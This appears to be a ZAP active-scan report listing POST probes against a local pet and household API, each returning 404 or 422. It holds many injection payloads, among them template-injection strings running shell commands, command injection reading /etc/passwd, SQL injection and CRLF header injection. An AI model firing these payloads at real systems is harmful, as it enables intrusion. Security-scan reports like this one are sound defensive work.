* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj{@math key=\"5418\" method=\"multiply\" operand=\"5740\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj{{4819*1482}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj{{92850|add:16790}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj{{=8691*6976}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("zj{{print \"7508\" \"5519\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations/
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations/%257BhouseholdId%257D/accept
  * Node Name: `http://host.docker.internal:3299/api/invitations/{householdId}/accept`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations/%257BhouseholdId%257D/accept/
  * Node Name: `http://host.docker.internal:3299/api/invitations/{householdId}/accept/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations/%257BhouseholdId%257D/decline
  * Node Name: `http://host.docker.internal:3299/api/invitations/{householdId}/decline`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations/%257BhouseholdId%257D/decline/
  * Node Name: `http://host.docker.internal:3299/api/invitations/{householdId}/decline/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("Set-cookie: Tamper=c64f636f-f8c2-4a5d-86a2-292f916be8a3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("URL='http://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("\"+response.write(29,087*68,064)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("any?\nSet-cookie: Tamper=c64f636f-f8c2-4a5d-86a2-292f916be8a3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("any?\r\nSet-cookie: Tamper=c64f636f-f8c2-4a5d-86a2-292f916be8a3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("any?\r\nSet-cookie: Tamper=c64f636f-f8c2-4a5d-86a2-292f916be8a3\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("any\nSet-cookie: Tamper=c64f636f-f8c2-4a5d-86a2-292f916be8a3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("any\r\nSet-cookie: Tamper=c64f636f-f8c2-4a5d-86a2-292f916be8a3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("any\r\nSet-cookie: Tamper=c64f636f-f8c2-4a5d-86a2-292f916be8a3\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("http://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("https://8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("https://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("response.write(29,087*68,064)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("uxTwOEanauoQwDMXISyHrkhjcZEEPMZUAUYCwVEDytisadqChUUPaArKBIajSNvVNkqIXbUkxgaVAbgODKHMqvNPXigHNuhZlvismkvbgKnZWQtfEXXYQUXGJMnOdZJRuTWBmclcmRksyHZtxWWLToEEJiJqZktAmXJibGhcIxjaxcKFACdeBuERWeylqLIRNtvlgfAxDnugnNBxmEwLkRghFNlIsGLkCKUwudotDuYCPTLfOvfYtordwUhQGdrwyakcvENoWIcJEdfLlgQnuSYBeejLRBXshDRdbkNWYDHjBTIKyfZxaDsfmqgTqQwDcjxJsmQwuKQKrQwJriQXFtlAgtjfWJRGPkjwoQQgfqJnYmRSypsTqvIdHsGjYnmEZXOLdmSNHPTwYGjlrPHrwrPQgKcoiRtWDeEmfsLUKpRACFsPvtCuSpxgAsMAtBNVjwZOlHnIoKhBpCkEufTRacqLPCCBNeEcfBypldksSMSrDcbRDXOCGGewlGJYpFW)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets
  * Node Name: `http://host.docker.internal:3299/api/pets ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
